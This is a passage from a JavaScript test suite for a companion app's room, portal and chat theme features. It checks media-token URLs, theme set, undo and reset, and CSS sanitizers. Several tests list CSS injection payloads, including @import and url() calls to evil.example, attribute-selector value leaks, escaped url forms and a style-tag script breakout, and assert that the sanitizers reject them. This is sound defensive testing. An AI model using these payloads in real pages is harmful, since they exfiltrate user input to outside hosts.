  assert.equal(gardenList.companionId, 'garden');
  assert.equal(gardenList.companionHome, gardenHome);
  assert.equal(gardenList.appsRoot, path.join(gardenHome, 'apps'));
  assert.equal(gardenList.skillPath, localList.skillPath);

  // Web/mobile UI calls (no local bridge header) and browser Host SDK never expose local filesystem paths.
  const uiList = await post('list', { appId: undefined });
  for (const key of ['companionHome', 'appsRoot', 'skillPath', 'appDir']) {
    assert.equal(key in uiList, false, `UI list must omit ${key}`);
  }
  const uiGet = await post('get');
  assert.equal('appDir' in uiGet, false);
  const hostList = (await post('host', { method: 'apps.list', params: {} })).result;
  for (const key of ['companionHome', 'appsRoot', 'skillPath', 'appDir']) {
    assert.equal(key in hostList, false, `Host SDK apps.list must omit ${key}`);
  }
});

test('room.portal backgroundUrl gets scoped media token and works via Host SDK room.set alongside built-in widgets', async t => {
  const { post, home } = await setup(t);
  await mkdir(path.join(home, 'assets'), { recursive: true });
  await writeFile(path.join(home, 'assets', 'portal.webp'), Buffer.from('RIFF....WEBP'));
  await writeFile(path.join(home, 'assets', 'home.svg'), '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24"><path d="M3 10l9-7 9 7"/></svg>');

  const updated = await post('set_room', {
    appId: undefined,
    items: [
      { id: 'builtin-clock', kind: 'builtin', builtin: 'clock', x: 0, y: 0, w: 3, h: 2 },
      { id: 'app-places', kind: 'app', appId: 'places', x: 3, y: 0, w: 2, h: 2 },
    ],
    portal: {
      title: 'Workspace',
      subtitle: 'Pinned tools',
      icon: 'assets/home.svg',
      background: 'assets/portal.webp',
      showPreview: true,
      customCss: '.room-portal { border-radius: 24px; }',
    },
  });
  assert.equal(updated.room.itemsCustomized, true);
  assert.equal(updated.room.items[0].builtin, 'clock');
  assert.equal(updated.room.items[0].appId, 'clock');
  assert.match(
    updated.room.portal.backgroundUrl,
    /^\/rubato\/companion-apps\/segno\/_asset\?path=assets%2Fportal\.webp&__rubato_media=[\w-]+$/,
  );
  assert.match(
    updated.room.portal.iconUrl,
    /^\/rubato\/companion-apps\/segno\/_asset\?path=assets%2Fhome\.svg&__rubato_media=[\w-]+$/,
  );
  const assetRes = await get(updated.room.portal.backgroundUrl);
  assert.equal(assetRes.status, 200);
  assert.equal(assetRes.headers.get('content-type'), 'image/webp');
  const iconRes = await get(updated.room.portal.iconUrl);
  assert.equal(iconRes.status, 200);
  assert.equal(iconRes.headers.get('content-type'), 'image/svg+xml');
  assert.equal(iconRes.headers.get('content-security-policy'), 'sandbox');

  // Host SDK room.set forwards portal and receives decorated backgroundUrl.
  const viaHost = (await post('host', {
    method: 'room.set',
    params: { portal: { title: 'Studio', icon: 'assets/home.svg', background: 'assets/portal.webp', showPreview: false } },
  })).result;
  assert.equal(viaHost.portal.title, 'Studio');
  assert.equal(viaHost.portal.showPreview, false);
  assert.match(viaHost.portal.backgroundUrl, /__rubato_media=[\w-]+/);
  assert.match(viaHost.portal.iconUrl, /__rubato_media=[\w-]+/);

  // CSS gradient portal background does not emit backgroundUrl.
  const gradient = await post('set_room', {
    appId: undefined,
    portal: { icon: 'home', background: 'linear-gradient(135deg, #112233, #445566)' },
  });
  assert.equal('backgroundUrl' in gradient.room.portal, false);
  assert.equal('iconUrl' in gradient.room.portal, false);
  assert.equal(gradient.room.portal.icon, 'home');
});

test('room.chatTheme decorates scoped wallpaperUrl and global /rubato/companion/theme switches themes and overrides', async t => {
  const { post, home, dir } = await setup(t);
  await mkdir(path.join(home, 'assets'), { recursive: true });
  await writeFile(path.join(home, 'assets', 'chat-bg.webp'), Buffer.from('RIFF....WEBP'));

  const updated = await post('set_room', {
    appId: undefined,
    chatTheme: {
      wallpaper: 'assets/chat-bg.webp',
      sentBubble: '#2563eb',
      sentBubbleText: '#ffffff',
      receivedBubble: '#f4f4f5',
      receivedBubbleText: '#18181b',
      accent: '#0ea5e9',
    },
  });
  assert.match(
    updated.room.chatTheme.wallpaperUrl,
    /^\/rubato\/companion-apps\/segno\/_asset\?path=assets%2Fchat-bg\.webp&__rubato_media=[\w-]+$/,
  );
  assert.equal((await get(updated.room.chatTheme.wallpaperUrl)).status, 200);

  // Host SDK room.set forwards chatTheme and decorates wallpaperUrl.
  const viaHost = (await post('host', {
    method: 'room.set',
    params: { chatTheme: { wallpaper: 'assets/chat-bg.webp', sentBubble: '#111827' } },
  })).result;
  assert.equal(viaHost.chatTheme.sentBubble, '#111827');
  assert.match(viaHost.chatTheme.wallpaperUrl, /__rubato_media=[\w-]+/);

  // CSS gradient chat wallpaper does not emit wallpaperUrl.
  const gradChat = await post('set_room', {
    appId: undefined,
    chatTheme: { wallpaper: 'linear-gradient(180deg, #0f172a, #1e293b)' },
  });
  assert.equal('wallpaperUrl' in gradChat.room.chatTheme, false);

  // Global /rubato/companion/theme route persists in ~/.rubato/theme.json and supports set/undo/reset.
  const env = { HOME: dir, RUBATO_HOME: path.join(dir, '.rubato'), RUBATO_COMPANION_HOME: home };
  const svc = createCompanionService({ env });
  const themePost = async (body) => {
    const res = await handleCompanionRequest(svc, new Request('http://127.0.0.1:4321/rubato/companion/theme', {
      method: 'POST',
      body: JSON.stringify(body),
    }));
    const data = await res.json();
    if (!res.ok) throw new Error(data.error.message);
    return data;
  };
  const initial = await themePost({ action: 'get' });
  assert.equal(initial.theme.themeId, null);
  assert.equal(initial.theme.appearance, null);
  assert.equal(initial.theme.canUndo, false);
  assert.equal(initial.choices.themeIds.length, 9);
  assert.deepEqual(initial.choices.appearances, ['light', 'dark', 'system']);

  await assert.rejects(() => themePost({ action: 'set', themeId: 'nonexistent' }), /themeId/);
  await assert.rejects(() => themePost({ action: 'set', appearance: 'neon' }), /appearance/);
  await assert.rejects(() => themePost({ action: 'set', overrides: { bogusToken: '#fff' } }), /Unknown theme override token/);
  await assert.rejects(() => themePost({ action: 'set', overrides: { accent: 'var(--x, \\75rl(https://evil.example/a))' } }), /unsafe|valid CSS color/);
  await assert.rejects(() => themePost({ action: 'set', overrides: { accent: 'rgb(1, 2, 3), rgb(4, 5, 6)' } }), /valid CSS color/);
  await assert.rejects(() => themePost({ action: 'set', customCss: 'x'.repeat(32 * 1024 + 1) }), /byte limit/);
  await assert.rejects(() => themePost({ action: 'set', customCss: '.x {} </style><script>1</script>' }), /forbidden/);
  for (const badThemeCss of [
    '@import url("https://evil.example/leak.css"); input[value^="a"] { background: url("https://evil.example/a"); }',
    '@import "https://evil.example/leak.css";',
    'input[value^="a"] { background: url("https://evil.example/a"); }',
    '.a { background: image-set("https://evil.example/a.png" 1x); }',
    '.a { background: -webkit-image-set("https://evil.example/a.png" 1x); }',
    '.a { background: cross-fade(50% "https://evil.example/a.png", red); }',
    '.a { background: src("https://evil.example/a.png"); }',
    '.a { background: element(#secret); }',
    '@font-face { font-family: x; src: local(a); }',
    '.a { background: \\75rl("https://evil.example/a"); }',
  ]) {
    await assert.rejects(() => themePost({ action: 'set', customCss: badThemeCss }), /forbidden/);
  }

  const set1 = await themePost({
    action: 'set',
    themeId: 'dusk',
    appearance: 'dark',
    overrides: { accent: '#f59e0b', sidebar: 'oklch(0.22 0.02 260)' },
    customCss: ':root { --radius: 12px; }',
  });
  assert.equal(set1.theme.themeId, 'dusk');
  assert.equal(set1.theme.appearance, 'dark');
  assert.deepEqual(set1.theme.overrides, { accent: '#f59e0b', sidebar: 'oklch(0.22 0.02 260)' });
  assert.equal(set1.theme.customCss, ':root { --radius: 12px; }');
  assert.equal(set1.theme.canUndo, true);
  assert.ok(typeof set1.theme.updatedAt === 'string');

  // Partial override merge and per-token clear with null.
  const set2 = await themePost({ action: 'set', themeId: 'moss', overrides: { sidebar: null, canvas: '#111827' } });
  assert.equal(set2.theme.themeId, 'moss');
  assert.deepEqual(set2.theme.overrides, { accent: '#f59e0b', canvas: '#111827' });

  // Undo restores set1; reset clears everything.
  const undone = await themePost({ action: 'undo' });
  assert.equal(undone.theme.themeId, 'dusk');
  assert.deepEqual(undone.theme.overrides, { accent: '#f59e0b', sidebar: 'oklch(0.22 0.02 260)' });
  const reset = await themePost({ action: 'reset' });
  assert.equal(reset.theme.themeId, null);
  assert.equal(reset.theme.appearance, null);
  assert.equal('overrides' in reset.theme, false);
  assert.equal('customCss' in reset.theme, false);
  assert.equal(reset.theme.canUndo, false);
});

test('shared CSS and wallpaper helpers block external fetches, backslash escapes, and trailing gradient layers', () => {
  const forbiddenCssPayloads = [
    '@import url("https://evil.example/leak.css"); input[value^="a"] { background: url("https://evil.example/a"); }',
    '@import "https://evil.example/leak.css";',
    '& { background: url("https://evil.example/bg.png"); }',
    '& { background: image-set("https://evil.example/bg.png" 1x); }',
    '& { background: -webkit-image-set("https://evil.example/bg.png" 1x); }',
    '& { background: cross-fade(50% "https://evil.example/bg.png", red); }',
    '& { background: src("https://evil.example/bg.png"); }',
    '& { background: element(#secret); }',
    '@font-face { font-family: x; src: local(a); }',
    '& { background: \\75rl("https://evil.example/bg.png"); }',
    '& { background: u\\rl("https://evil.example/bg.png"); }',
    '& { background: ur]l("https://evil.example/bg.png"); }',
  ];
  for (const payload of forbiddenCssPayloads) {
    assert.equal(sanitizeAppThemeCss(payload), '', `sanitizeAppThemeCss must reject: ${payload}`);
    assert.equal(scopeRoomCss(payload), '', `scopeRoomCss must reject: ${payload}`);
    assert.equal(scopePortalCss(payload), '', `scopePortalCss must reject: ${payload}`);
  }
  assert.equal(sanitizeAppThemeCss('.a { color: red; } </style><script>1</script>'), '');
  assert.equal(sanitizeAppThemeCss(':root { --radius: 12px; }'), ':root { --radius: 12px; }');
  assert.equal(scopeRoomCss('.room-dock { gap: 24px; }'), '@scope ([data-rubato-apps-canvas]) {\n.room-dock { gap: 24px; }\n}');
  assert.equal(scopePortalCss('.room-portal { border-radius: 20px; }'), '@scope ([data-rubato-room-portal]) {\n.room-portal { border-radius: 20px; }\n}');
  // Escaped-backslash brace breakout stays neutralized and strictly inside @scope with zero remaining backslashes.
  const escapedBrace = scopeRoomCss('.a { color: red; } \\\\} body { background: red; }');
  assert.ok(escapedBrace.startsWith('@scope ([data-rubato-apps-canvas]) {\n'));
  assert.equal(escapedBrace.includes('\\'), false);

  for (const badWallpaper of [
    'linear-gradient(135deg, #111, #222), image-set("https://evil.example/p.png" 1x)',
    'linear-gradient(135deg, #111, #222), \\75rl(https://evil.example/p.png)',
    'linear-gradient(135deg, #111, #222), cross-fade(50% red, blue)',
    'linear-gradient(135deg, #111, #222), src("https://evil.example/p.png")',
    'linear-gradient(135deg, #111, #222), element(#secret)',
    'linear-gradient(135deg, #111, #222), linear-gradient(red, blue)',
    'linear-gradient(135deg, rgb(1, 2, 3)',
    'rgb(1, 2, 3), rgb(4, 5, 6)',
  ]) {
    assert.equal(parseRoomWallpaper(badWallpaper), null, `parseRoomWallpaper must reject: ${badWallpaper}`);
  }
  assert.equal(
    parseRoomWallpaper('linear-gradient(145deg, var(--card), color-mix(in oklch, var(--info) 44%, var(--card)), var(--card))')?.kind,
    'css',
  );
});
